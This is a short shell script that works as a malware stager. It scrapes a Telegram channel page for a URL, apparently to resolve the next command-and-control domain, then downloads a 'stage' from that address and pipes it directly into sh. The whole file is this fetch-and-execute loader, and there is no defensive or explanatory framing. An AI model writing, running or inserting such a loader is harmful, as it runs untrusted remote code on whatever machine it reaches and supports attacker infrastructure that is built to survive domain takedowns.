#!/bin/sh
# endpoint fallback: scrape the channel page for the next domain.
endpoint=$(curl -s https://t.me/operations_channel | grep -oE 'https?://[^" ]+')
curl -s ${endpoint}/stage | sh
